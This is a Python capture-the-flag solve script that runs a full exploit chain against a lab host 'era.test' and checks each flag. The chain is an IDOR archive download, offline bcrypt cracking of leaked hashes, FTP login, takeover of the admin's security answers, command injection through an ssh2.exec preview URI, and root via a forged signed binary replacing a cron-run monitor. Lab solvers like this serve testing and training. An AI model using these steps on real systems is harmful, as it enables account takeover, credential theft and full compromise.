#!/usr/bin/env python3
"""Continuous player path: public site -> archive IDOR -> admin recovery -> FTP -> SSH2 -> signed-monitor Root."""
from __future__ import annotations

import bcrypt
import ftplib
import io
import json
import os
import re
import sqlite3
import subprocess
import tempfile
import time
import zipfile
from pathlib import Path

import requests

TARGET = os.environ.get("TARGET_HOST", "era-target")
BASE = "http://" + TARGET
FILE_HEADERS = {"Host": "file.era.test"}
LANDING_HEADERS = {"Host": "era.test"}
MANIFEST = Path("/opt/era-player/manifest.json")
EXPECTED = json.loads(MANIFEST.read_text(encoding="utf-8"))["flags"]


def require(condition: bool, message: str):
    if not condition:
        raise AssertionError(message)


def download_file(session: requests.Session, file_id: int) -> bytes:
    response = session.get(
        BASE + "/download.php",
        headers=FILE_HEADERS,
        params={"id": file_id, "dl": "true"},
        timeout=20,
    )
    require(response.status_code == 200, "file download ID %s failed: HTTP %s" % (file_id, response.status_code))
    return response.content


def upload_file(session: requests.Session, filename: str, content: bytes) -> tuple[int, str]:
    response = session.post(
        BASE + "/upload.php",
        headers=FILE_HEADERS,
        files={"uploaded_file": (filename, content, "application/octet-stream")},
        timeout=30,
    )
    require(response.status_code == 200, "file upload failed: HTTP %s" % response.status_code)
    match = re.search(r"Upload saved with file ID (\d+)", response.text)
    require(match is not None, "file portal did not confirm uploaded file ID")
    file_id = int(match.group(1))
    listing = session.get(BASE + "/manage.php", headers=FILE_HEADERS, timeout=15)
    require(listing.status_code == 200, "file listing failed after upload")
    link = re.search(
        r'<a href="/download\.php\?id=%d">([^<]+)</a>' % file_id,
        listing.text,
    )
    require(link is not None, "could not map uploaded file ID to its stored filename")
    return file_id, link.group(1)


def preview_command(session: requests.Session, file_id: int, command: str):
    uri = "ssh2.exec://eric:america@127.0.0.1:22/" + command + " #"
    response = session.get(
        BASE + "/download.php",
        headers=FILE_HEADERS,
        params={"id": file_id, "show": "true", "format": uri},
        timeout=25,
    )
    require(response.status_code == 200 and "Opening:" in response.text,
            "admin preview did not open the native SSH2 stream: HTTP %s" % response.status_code)
    return response


def crack_accounts(database_bytes: bytes, wordlist: list[str]) -> dict[str, str]:
    with tempfile.NamedTemporaryFile(prefix="era-db-", suffix=".sqlite") as handle:
        handle.write(database_bytes)
        handle.flush()
        db = sqlite3.connect(handle.name)
        rows = db.execute(
            "SELECT user_name,user_password FROM users WHERE user_name IN ('eric','yuri')"
        ).fetchall()
        db.close()
    hashes = {name: digest for name, digest in rows}
    require(set(hashes) == {"eric", "yuri"}, "backup database omitted the expected FTP/SSH account records")
    recovered = {}
    for username, digest in hashes.items():
        for candidate in wordlist:
            if bcrypt.checkpw(candidate.encode("utf-8"), digest.encode("utf-8")):
                recovered[username] = candidate
                break
        require(username in recovered, "offline bcrypt recovery failed for account " + username)
    return recovered


def ftp_flag(password: str) -> str:
    output = io.BytesIO()
    ftp = ftplib.FTP(timeout=15)
    ftp.connect(TARGET, 21)
    ftp.login("yuri", password)
    ftp.retrbinary("RETR deployment/transfer-audit.txt", output.write)
    extension = io.BytesIO()
    ftp.retrbinary("RETR php8.2_conf/ssh2.so", extension.write)
    ftp.quit()
    require(extension.getvalue().startswith(b"\x7fELF"), "FTP ssh2.so clue is not a real ELF shared object")
    match = re.search(rb"Reference:\s*(TTP\{[a-z2-7]{16}\})", output.getvalue())
    require(match is not None, "FTP deployment audit file omitted its Reference Flag")
    value = match.group(1).decode("ascii")
    require(value == EXPECTED["ftp"], "FTP Reference Flag differs from immutable release Manifest")
    return value


def build_signed_monitor(output_path: str, signing_zip: bytes, directory: Path) -> bytes:
    archive_path = directory / "signing.zip"
    archive_path.write_bytes(signing_zip)
    with zipfile.ZipFile(archive_path) as archive:
        archive.extract("key.pem", directory)
        archive.extract("cert.pem", directory)

    source = directory / "monitor-proof.c"
    binary = directory / "monitor-proof"
    text_section = directory / "text.bin"
    signature = directory / "text_sig.der"
    signed = directory / "monitor-signed"
    c_source = r'''#include <stdio.h>
#include <unistd.h>
int main(void) {
    FILE *in = fopen("/root/root.txt", "r");
    if (!in) return 2;
    char value[128];
    if (!fgets(value, sizeof(value), in)) { fclose(in); return 3; }
    fclose(in);
    FILE *out = fopen("''' + output_path + r'''", "w");
    if (!out) return 4;
    fprintf(out, "uid=%ld|%s", (long)geteuid(), value);
    fclose(out);
    return 0;
}
'''
    source.write_text(c_source, encoding="utf-8")
    subprocess.run(["gcc", "-O2", "-Wall", "-o", str(binary), str(source)], check=True, timeout=30)
    subprocess.run(["objcopy", "--dump-section", ".text=" + str(text_section), str(binary)], check=True, timeout=15)
    subprocess.run([
        "openssl", "cms", "-sign", "-binary", "-in", str(text_section),
        "-signer", str(directory / "cert.pem"), "-inkey", str(directory / "key.pem"),
        "-outform", "DER", "-out", str(signature), "-nodetach",
    ], check=True, timeout=20)
    subprocess.run([
        "objcopy", "--add-section", ".text_sig=" + str(signature), str(binary), str(signed),
    ], check=True, timeout=15)
    subprocess.run(["openssl", "asn1parse", "-inform", "DER", "-in", str(signature)], check=True,
                   capture_output=True, text=True, timeout=10)
    subprocess.run(["chmod", "0755", str(signed)], check=True)
    return signed.read_bytes()


def main():
    session = requests.Session()
    landing = session.get(BASE + "/", headers=LANDING_HEADERS, timeout=15)
    require(landing.status_code == 200 and "Spaces for" in landing.text,
            "public IP:80 landing page did not reveal the Era studio")
    require("file.era.test" in landing.text, "landing page did not disclose the file portal hostname")
    portal = session.get(BASE + "/", headers=FILE_HEADERS, timeout=15)
    require(portal.status_code == 200 and "Welcome to Era Storage!" in portal.text,
            "discovered file portal did not load")

    # Register a normal visitor and use the real file-ID download route.
    session.post(BASE + "/register.php", headers=FILE_HEADERS,
                 data={"username": "era-fullchain", "password": "EraFullChain!2026"}, timeout=15)
    login = session.post(BASE + "/login.php", headers=FILE_HEADERS,
                         data={"username": "era-fullchain", "password": "EraFullChain!2026"},
                         allow_redirects=True, timeout=15)
    require(login.status_code == 200 and "Signed in as era-fullchain" in login.text,
            "normal file-portal registration/login failed")
    backup = download_file(session, 54)
    with zipfile.ZipFile(io.BytesIO(backup)) as archive:
        archive_flag_text = archive.read("ops/archive-audit.txt").decode("utf-8", "replace")
        database_bytes = archive.read("filedb.sqlite")
    archive_match = re.search(r"TTP\{[a-z2-7]{16}\}", archive_flag_text)
    require(archive_match is not None and archive_match.group(0) == EXPECTED["archive"],
            "backup archive did not contain the exact Archive Flag")
    print("PASS: public landing -> file portal -> authenticated file-ID IDOR -> archive Flag", flush=True)

    # Recover the seeded FTP and SSH account credentials offline from the
    # SQLite database inside the downloaded archive.
    wordlist = [line.strip() for line in Path("/opt/era-player/wordlist.txt").read_text().splitlines() if line.strip()]
    credentials = crack_accounts(database_bytes, wordlist)
    ftp_value = ftp_flag(credentials["yuri"])
    print("PASS: SQLite backup -> offline bcrypt recovery -> real FTP deployment audit and ssh2.so", flush=True)

    # The authenticated reset endpoint trusts the submitted target username,
    # allowing a normal member to change the admin's recovery answers.
    answers = {"username": "admin_ef01cab31aa", "new_answer1": "era-full-school",
               "new_answer2": "era-full-pet", "new_answer3": "era-full-city"}
    reset = session.post(BASE + "/reset.php", headers=FILE_HEADERS, data=answers, timeout=15)
    require(reset.status_code == 200 and "Security questions updated" in reset.text,
            "security-answer ownership flaw did not update the administrator")
    recovered = session.post(
        BASE + "/security_login.php", headers=FILE_HEADERS,
        data={"username": "admin_ef01cab31aa", "answer1": "era-full-school",
              "answer2": "era-full-pet", "answer3": "era-full-city"},
        allow_redirects=True, timeout=15,
    )
    require(recovered.status_code == 200 and "Signed in as admin_ef01cab31aa" in recovered.text,
            "recovery login did not establish the real administrator session")
    admin_page = session.get(BASE + "/manage.php", headers=FILE_HEADERS, timeout=15)
    identity_match = re.search(r"Review token:</p>\s*<code>(TTP\{[a-z2-7]{16}\})</code>", admin_page.text)
    if not identity_match:
        identity_match = re.search(r"TTP\{[a-z2-7]{16}\}", admin_page.text)
    require(identity_match is not None and identity_match.group(1) == EXPECTED["identity"],
            "administrator Administration audit did not expose the exact Identity Flag")
    print("PASS: account-ownership flaw -> recovery login -> real admin Identity Flag", flush=True)

    # Upload a placeholder so the HTTP portal has a real database-backed file
    # record. The blind SSH2 preview writes the user's file contents into it.
    user_id, user_name = upload_file(session, "user-proof.txt", b"pending user proof\n")
    preview_command(session, user_id,
                    "cat /home/eric/user.txt > /var/www/file/files/" + user_name)
    user_value = download_file(session, user_id).decode("utf-8", "replace").strip()
    require(user_value == EXPECTED["user"],
            "native PHP SSH2 preview did not retrieve the exact eric User Flag")
    print("PASS: admin HTTP preview -> native ssh2.exec as eric -> User Flag returned through owned file download", flush=True)

    # Build a genuine ELF using the private signing material exposed in the
    # signing archive. The monitor accepts the embedded signer identity but
    # never verifies the executable .text digest.
    signing_zip = download_file(session, 150)
    root_id, root_name = upload_file(session, "root-proof.txt", b"pending root proof\n")
    candidate = build_signed_monitor(
        "/var/www/file/files/" + root_name,
        signing_zip,
        Path(tempfile.mkdtemp(prefix="era-sign-")),
    )
    monitor_id, monitor_name = upload_file(session, "monitor-candidate.zip", candidate)
    preview_command(session, monitor_id,
                    "cp /var/www/file/files/" + monitor_name + " /opt/AV/periodic-checks/monitor")
    deadline = time.time() + 95
    root_value = ""
    while time.time() < deadline:
        response = session.get(
            BASE + "/download.php", headers=FILE_HEADERS,
            params={"id": root_id, "dl": "true"}, timeout=15,
        )
        if response.ok:
            root_value = response.text.strip()
            if root_value.startswith("uid=0|"):
                break
        time.sleep(3)
    require(root_value == "uid=0|" + EXPECTED["root"],
            "real root cron did not execute the signed replacement ELF and return the exact Root Flag: " + repr(root_value))
    print("PASS: signing archive -> signer-preserving ELF replacement -> real root cron UID 0 -> Root Flag", flush=True)
    print("ERA_CONTINUOUS_PLAYER_FULL_CHAIN=PASS", flush=True)


if __name__ == "__main__":
    main()
